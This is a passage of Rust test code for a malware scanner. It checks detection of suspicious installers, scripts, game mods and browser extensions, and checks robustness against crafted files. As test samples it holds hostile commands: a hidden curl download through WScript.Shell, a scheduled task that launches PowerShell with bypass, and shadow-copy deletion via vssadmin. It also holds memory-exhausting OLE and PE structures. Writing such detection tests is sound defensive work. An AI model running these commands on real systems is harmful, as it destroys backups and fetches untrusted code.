    assert!(role(&["GetStealerLogs"], 5000).unwrap().contains("stealing"));
    assert_eq!(engine::net_names(b"BSJB\x01\0\x01\0\0\0\0\0\xff\xff\xff\xff"), None);
}

/// False-alarm check of `pe_role` and `hides_imports` over the clean programs under SPINY_SCAN (folders separated by ';').
#[test]
#[ignore]
fn program_roles_on_dirs() {
    let mut n = 0;
    for dir in std::env::var("SPINY_SCAN").expect("SPINY_SCAN").split(';') {
        for e in walkdir::WalkDir::new(dir).into_iter().flatten().filter(|e| e.file_type().is_file()) {
            let ext = engine::ext_of(&e.path().to_string_lossy());
            if ![".exe", ".dll", ".scr", ".cpl", ".ocx", ".pyd", ".node"].contains(&ext.as_str()) || e.metadata().map_or(true, |m| m.len() > 12 << 20) { continue }
            let Ok(data) = std::fs::read(e.path()) else { continue };
            n += 1;
            let sections = engine::pe_sections(&data);
            let imports = engine::pe_imports(&data, &sections);
            if let Some(r) = engine::pe_role(&imports).or(engine::hides_imports(&data, &sections, &imports).then_some("no import list"))
                .or(engine::poses_as_library(&engine::pe_exports(&data, &sections), &data).then_some("poses as a library"))
                .or(engine::net_names(&data).and_then(|n| engine::net_role(&n))) {
                println!("HIT {r} {}", e.path().display());
            }
        }
    }
    println!("scripts checked: {n}");
}

/// Model training input: features of the clean programs under SPINY_SCAN (folders separated by ';').
#[test]
#[ignore]
fn features_from_dirs() {
    let dirs = std::env::var("SPINY_SCAN").expect("SPINY_SCAN");
    for dir in dirs.split(';') {
        for e in walkdir::WalkDir::new(dir).into_iter().flatten().filter(|e| e.file_type().is_file()) {
            let ext = engine::ext_of(&e.path().to_string_lossy());
            if ![".exe", ".dll", ".sys", ".scr", ".cpl", ".ocx", ".pyd", ".node"].contains(&ext.as_str()) { continue }
            if e.metadata().map_or(true, |m| m.len() > 64 << 20) { continue }
            let Ok(data) = std::fs::read(e.path()) else { continue };
            let f = crate::model::features(&data);
            if !f.is_empty() {
                println!("FEAT\t{}\t{}", e.path().display(), f.iter().map(u32::to_string).collect::<Vec<_>>().join(","));
            }
        }
    }
}

#[test]
fn installer_files_get_their_real_names() {
    let script = b"var shell = 1;";
    let cab = crate::fuzz_tests::cabinet(&[(0, 0, 1)], &[(script.len(), 0, 0)], &crate::fuzz_tests::block(script, script.len() as u16)); // its file is called "x"
    let (mut pool, mut text) = (vec![0u8; 4], vec![]);
    for s in ["x", "Main", "RUN~1.JS|run me.js"] {
        pool.extend([s.len() as u8, 0, 1, 0]);
        text.extend(s.as_bytes());
    }
    // File, Component, FileName, FileSize, Version, Language, Attributes, Sequence
    let row = [&[1u8, 0, 2, 0, 3, 0][..], &(script.len() as u32 | 1 << 31).to_le_bytes(), &[0, 0, 0, 0, 0, 0x80, 1, 0x80]].concat();
    let named = |table: Vec<u8>| crate::docs::msi_named(vec![("!_StringPool".into(), pool.clone()), ("!_StringData".into(), text.clone()), ("!File".into(), table), ("cab1".into(), cab.clone())]).pop().unwrap();
    assert_eq!(named(row), ("run me.js".to_string(), script.to_vec()));
    assert_eq!(named(vec![1, 2, 3]).0, "x"); // a damaged table: still opened
    assert_eq!(named(vec![]).0, "cab1");
    // what an installer of these files, with one custom action of this kind, is told to be
    let lure = |files: &[(&str, u32)], action: u16, hidden: usize| {
        let (mut pool, mut text) = (vec![0u8; 4], vec![]);
        for s in files.iter().map(|f| f.0) {
            pool.extend([s.len() as u8, 0, 1, 0]);
            text.extend(s.as_bytes());
        }
        let refs = |f: &dyn Fn(usize) -> u16| (0..files.len()).flat_map(|i| f(i).to_le_bytes()).collect::<Vec<u8>>();
        let own = refs(&|i| i as u16 + 1);
        let sizes: Vec<u8> = files.iter().flat_map(|f| (f.1 | 1 << 31).to_le_bytes()).collect();
        let (none, set) = (refs(&|_| 0), refs(&|_| 0x8000));
        let table = [&own[..], &own, &own, &sizes, &none, &none, &set, &set].concat();
        let action = [&[1u8, 0][..], &(action | 0x8000).to_le_bytes(), &[0; 4]].concat();
        crate::docs::check_msi(&[("!_StringPool".into(), pool), ("!_StringData".into(), text), ("!File".into(), table), ("!CustomAction".into(), action),
            ("Binary.data".into(), vec![7; hidden])]).join("; ")
    };
    assert!(lure(&[("a.csproj", 900), ("MSBuild.exe", 250_000)], 50, 0).contains("source code"));
    assert!(lure(&[("run.cmd", 900), ("x.xml", 40_000)], 34, 0).contains("only scripts"));
    assert!(lure(&[("readme.txt", 900)], 6, 400_000).contains("hidden data"));
    assert_eq!(lure(&[("run.cmd", 900), ("app.exe", 40_000)], 34, 0), "");
    assert_eq!(lure(&[("run.cmd", 900), ("x.xml", 40_000)], 51, 0), "");
    assert_eq!(lure(&[("app.exe", 900_000)], 6, 400_000), "");
}

#[test]
fn wrapper_installers_are_flagged() {
    // tables as in a real .msi: a string pool (length, uses), then CustomAction column by column
    let msi = |acts: &[(u16, &str)], extra: &[(&str, &str)]| {
        let (mut pool, mut text, mut cols) = (vec![0u8; 4], vec![], [vec![], vec![], vec![], vec![]]);
        for (i, (kind, source)) in acts.iter().enumerate() {
            pool.extend([source.len() as u8, 0, 1, 0]);
            text.extend(source.as_bytes());
            for (c, v) in cols.iter_mut().zip([i as u16 + 1, kind | 0x8000, i as u16 + 1, 0]) { c.extend(v.to_le_bytes()) }
        }
        let mut s = vec![("!_StringPool".to_string(), pool), ("!_StringData".into(), text), ("!CustomAction".into(), cols.concat())];
        s.extend(extra.iter().map(|(n, b)| (n.to_string(), b.as_bytes().to_vec())));
        crate::docs::check_msi(&s).join("; ")
    };
    let (script, files) = (("Binary.icEoFq3FXc7", "var a = 1;"), ("!File", "x"));
    assert!(msi(&[(5, "icEoFq3FXc7"), (226, "RLVGQAFEG5")], &[script, files]).contains("random name"));
    assert!(msi(&[(66, "InstBin")], &[]).contains("installs nothing"));
    // three old-style rows are as long as two new-style ones
    assert!(msi(&[(51, "A"), (51, "B"), (2, "InstBin")], &[]).contains("installs nothing"));
    // a named script, a script that starts no program, a program next to real files, a signed wrapper
    assert_eq!(msi(&[(5, "SetupHelper1"), (34, "INSTALLDIR")], &[("Binary.Setup.js", "var a = 1;"), files]), "");
    assert_eq!(msi(&[(5, "icEoFq3FXc7"), (51, "ARPNOREPAIR")], &[script, files]), "");
    assert_eq!(msi(&[(2, "helper.exe")], &[files]), "");
    assert_eq!(msi(&[(2, "helper.exe")], &[("DigitalSignature", "x")]), "");
    // what the hidden script does is judged like a .vbs
    assert!(msi(&[(6, "Run")], &[("Binary.Run", "CreateObject(\"WScript.Shell\").Run \"powershell -WindowStyle Hidden -Command whoami\", 0"), files]).contains("Hidden PowerShell"));
    // damaged tables
    assert!(crate::docs::check_msi(&[("!CustomAction".into(), vec![255; 16]), ("!_StringPool".into(), vec![0, 0, 0, 0, 0, 0, 255])]).is_empty());
}

#[test]
fn small_windows_scripts_that_fetch_or_hide_code_are_flagged() {
    let hit = |code: &str, ext: &str| crate::script::tricks(code.as_bytes(), ext);
    let run = "Set s = CreateObject(\"WScript.Shell\")\n";
    let fetch = format!("{run}s.Run \"cmd /c curl https://example.com/a -o %TEMP%\\a.txt\", 0, True\n");
    assert_eq!(hit(&fetch, ".vbs"), ["Suspicious script: Downloads and runs code"]);
    assert!(hit(&fetch.replace("curl", "ping"), ".vbs").is_empty());
    assert!(hit(&format!("{fetch}{}", "' a big clean script\n".repeat(1000)), ".vbs").is_empty());
    let task = format!("{run}s.Run \"schtasks /create /tn a /tr powershell -ep bypass\", 0\n");
    assert_eq!(hit(&task, ".vbs"), ["Suspicious script: Sets up a task that starts PowerShell"]);
    assert!(hit(&task.replace("schtasks", "notepad"), ".vbs").is_empty());
    let long = |n: usize| hit(&format!("{run}x = \"{}\"\n", "q7Zk".repeat(n)), ".vbs");
    assert_eq!(long(2500), ["Suspicious script: Runs code it decodes at run time"]);
    assert!(long(500).is_empty());
    let bundle = format!("try {{ new ActiveXObject(x) }} catch {{ new XMLHttpRequest() }} job.run(); shell = 'powershell';{}", "\nf(1);".repeat(200_000));
    assert!(hit(&bundle, ".js").is_empty());
    assert_eq!(hit(&format!("{bundle}; WScript.Quit()"), ".js"), ["Suspicious script: Downloads and runs code"]);
    let js = "var s = new ActiveXObject('WScript.Shell'); var p = '$x = New-Object Byte[] 9; $x[0] -bxor 7'; WScript.Quit();";
    assert_eq!(hit(js, ".js"), ["Suspicious script: Runs code it decodes at run time"]);
    assert!(hit(&js.replace("-bxor", "-band"), ".js").is_empty());
}

#[test]
fn mods_that_hide_their_code_are_flagged() {
    let s = sigs(None);
    let noise: Vec<u8> = (0..8192u32).map(|i| Sha256::digest(i.to_le_bytes())[0]).collect();
    let jar = |files: &[(&str, &[u8])]| {
        let mut z = zip::ZipWriter::new(std::io::Cursor::new(vec![]));
        for (n, b) in files {
            z.start_file(*n, zip::write::SimpleFileOptions::default()).unwrap();
            std::io::Write::write_all(&mut z, b).unwrap();
        }
        engine::check_bytes(&z.finish().unwrap().into_inner(), "m.jar", &s, &mut engine::Scanners::new(&s)).into_iter().map(|f| f.name).collect::<Vec<_>>()
    };
    let (info, loader) = (("fabric.mod.json", &b"{}"[..]), ("a/L.class", &b"\xca\xfe\xba\xbe defineClass"[..]));
    assert_eq!(jar(&[info, loader, ("a/vault.bin", &noise)]), ["Game mod that unpacks and runs hidden code"]);
    assert!(jar(&[info, loader, ("a/map.bin", &[7; 8192])]).is_empty());
    assert!(jar(&[info, loader, ("a/map.dat", &[b"\x1f\x8b", &noise[..]].concat())]).is_empty());
    assert!(jar(&[info, ("a/L.class", b"\xca\xfe\xba\xbe"), ("a/vault.bin", &noise)]).is_empty());
    assert!(jar(&[loader, ("a/vault.bin", &noise)]).is_empty()); // not a mod
    assert_eq!(jar(&[("META-INF/MANIFEST.MF", b"Main-Class: net.fabric.abc\r\n")]), ["Java program that poses as the Fabric mod loader"]);
    assert!(jar(&[("META-INF/MANIFEST.MF", b"Main-Class: net.fabricmc.loader.Main\r\n")]).is_empty());
}

#[test]
fn known_clean_files_on_the_list_are_no_malware() {
    let (elevate, other) = ("9b1fbf0c11c520ae714af8aa9af12cfd48503eedecd7398d8992ee94d1b4dc37", "ab".repeat(32));
    let k = Known::parse(&format!("{elevate}\n{other}\n"));
    assert!(k.get(elevate).is_none() && k.get(&other).is_some());
}

#[test]
fn self_unpacking_node_scripts_and_spying_extensions_are_flagged() {
    let node = |line: &str| format!("const c = require('child_process');\nconst f = new Function('a', 'b'); new Function('x'); eval(String.fromCharCode(1)); var d='{line}';");
    let hit = |code: &str| crate::script::tricks(code.as_bytes(), ".js").iter().any(|h| h.contains("Node.js"));
    assert!(hit(&node(&"q7Zk".repeat(3000))));
    assert!(!hit(&node(&"q7Zk\n".repeat(3000)))); // ordinary lines
    assert!(!hit(&node(&"q7Zk".repeat(20_000)))); // a big bundle
    assert!(!hit(&node(&"q7Zk".repeat(3000)).replace("child_process", "path")));

    let s = sigs(None);
    let extension = |manifest: &str, code: &str| {
        let mut z = zip::ZipWriter::new(std::io::Cursor::new(vec![]));
        for (n, b) in [("ext/manifest.json", manifest), ("ext/background.js", code), ("ext/icon.png", "png"), ("ext/a.css", "x")] {
            z.start_file(n, zip::write::SimpleFileOptions::default()).unwrap();
            std::io::Write::write_all(&mut z, b.as_bytes()).unwrap();
        }
        engine::check_bytes(&z.finish().unwrap().into_inner(), "ext.zip", &s, &mut engine::Scanners::new(&s)).iter().filter(|f| f.name.contains("Browser extension")).count()
    };
    let (all, hidden) = (r#"{"manifest_version": 3, "permissions": ["cookies"], "host_permissions": ["<all_urls>"]}"#, "var _0xab12 = 1;".repeat(300));
    assert_eq!(extension(all, &hidden), 1);
    assert_eq!(extension(all, "chrome.cookies.getAll({})"), 0);
    assert_eq!(extension(&all.replace("<all_urls>", "https://example.com/*"), &hidden), 0);
    // the same, unpacked in a folder
    let dir = std::env::temp_dir().join(format!("spinykit-ext-{}", std::process::id()));
    std::fs::create_dir_all(dir.join("js")).unwrap();
    let js = dir.join(r"js\background.js");
    std::fs::write(&js, &hidden).unwrap();
    let on_disk = |manifest: &str| {
        std::fs::write(dir.join("manifest.json"), manifest).unwrap();
        let (_, found) = engine::check_file(&js, &s, &mut engine::Scanners::new(&s), None, false, &HashSet::new(), 0).unwrap();
        // made-up hidden code also looks odd to the trained model; this test is about the extension's rights
        found.iter().map(|f| f.name.clone()).filter(|n| n != crate::model::SCRIPT_VERDICT).collect::<Vec<_>>()
    };
    let (spy, plain) = (on_disk(all), on_disk("{}"));
    std::fs::remove_dir_all(&dir).unwrap();
    assert!(spy.len() == 1 && spy[0].contains("Browser extension"), "{spy:?}");
    assert!(plain.is_empty(), "{plain:?}");
}

/// Small files built to use up all memory: without the limits each of these aborts the whole program.
#[test]
fn small_files_cannot_fill_memory() {
    let le = |v: usize| (v as u32).to_le_bytes();
    // a compound file whose sector list points at itself
    let mut ole = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1".to_vec();
    ole.resize(4096, 0xff);
    ole[0x1e..0x22].copy_from_slice(&[12, 0, 6, 0]);
    ole[0x44..0x48].copy_from_slice(&le(0));
    ole.resize(12288, 0);
    crate::docs::ole_streams(&ole);
    // lists of character codes that never close
    crate::script::payloads(&b"fromcharcode(1,2,".repeat(1 << 19));
    // one long string named by very many table rows
    let pool: Vec<u8> = [0u16, 0, 0, 1, 16, 0].iter().flat_map(|w| w.to_le_bytes()).collect();
    let n = 125_000;
    let table = [[1, 0].repeat(n), [2, 0x80].repeat(n), [1, 0].repeat(n), [0, 0].repeat(n)].concat();
    crate::docs::check_msi(&[("!_StringPool".into(), pool), ("!_StringData".into(), vec![b'a'; 1 << 20]), ("!CustomAction".into(), table)]);
    // 512 DLL entries sharing one table of 8192 functions
    let mut pe = vec![0u8; 0x2000];
    for (at, v) in [(0, &b"MZ"[..]), (0x3c, &le(0x40)), (0x40, b"PE\0\0"), (0x44, &[0x4c, 1, 1, 0]), (0x54, &[224, 0]), (0x58, &[0x0b, 1]), (0x58 + 92, &le(16)),
        (0x58 + 104, &le(0x1000)), (0x58 + 108, &le(0x4000)), (0x138, b".text"), (0x140, &le(0x20000)), (0x144, &le(0x1000)), (0x148, &le(0x20000)), (0x14c, &le(0x2000)), (0x15c, &le(0x6000_0020))] {
        pe[at..at + v.len()].copy_from_slice(v);
    }
    let mut s = vec![0u8; 0x20000];
    for o in (0..512).map(|i| i * 20) {
        for (at, v) in [(0, 0x5000), (12, 0x4000), (16, 0x5000)] { s[o + at..o + at + 4].copy_from_slice(&le(v)) }
    }
    s[0x3000..0x3200].fill(b'a');
    s[0x4000..0xc000].copy_from_slice(&le(0x4000).repeat(8192));
    pe.extend(s);
    assert_eq!(engine::pe_imports(&pe, &engine::pe_sections(&pe)).len(), 65_536);
}

/// A second name of a file takes the first one's result; a changed file is read again.
#[test]
fn hard_links_are_checked_once() {
    let dir = tmp();
    let cache = Cache::open(&dir.join("c.redb")).unwrap();
    let (a, b) = (dir.join("a.ps1"), dir.join("b.ps1"));
    std::fs::write(&a, "vssadmin.exe Delete Shadows /All /Quiet").unwrap();
    std::fs::hard_link(&a, &b).unwrap();
    assert!(crate::sys::shared_file(&a).is_some() && crate::sys::shared_file(&a) == crate::sys::shared_file(&b));
    // the first name's stored result is marked, so its reuse shows
    let scan = |files: Vec<PathBuf>| {
        let mut found = vec![];
        engine::scan(files.into_iter(), &sigs(None), Some(&cache), &HashSet::new(), &AtomicBool::new(false), |_, _| {}, |f| found.push((f.name, f.path)));
        found
    };
    let (ka, kb) = (a.to_string_lossy().to_string(), b.to_string_lossy().to_string());
    let hit = "Script: Deletes shadow copies (ransomware)".to_string();
    assert_eq!(scan(vec![a.clone()]), [(hit.clone(), ka.clone())]);
    assert_eq!(scan(vec![b.clone()]), [(hit.clone(), kb.clone())]);
    // 600 other files push the first name's result into the cache before the second name comes
    let fill: Vec<PathBuf> = (0..600).map(|i| { let p = dir.join(format!("{i}.txt")); std::fs::write(&p, "x").unwrap(); p }).collect();
    let (c, d) = (dir.join("c.ps1"), dir.join("d.ps1"));
    std::fs::write(&c, "vssadmin.exe  Delete Shadows /All /Quiet").unwrap();
    std::fs::hard_link(&c, &d).unwrap();
    let mut found = scan([c.clone()].into_iter().chain(fill).chain([d.clone()]).collect());
    found.sort();
    assert_eq!(found, [(hit.clone(), c.to_string_lossy().to_string()), (hit, d.to_string_lossy().to_string())]);
    std::fs::write(&b, "Write-Host hello, nothing bad here").unwrap();
    assert!(scan(vec![a, b]).is_empty());
}
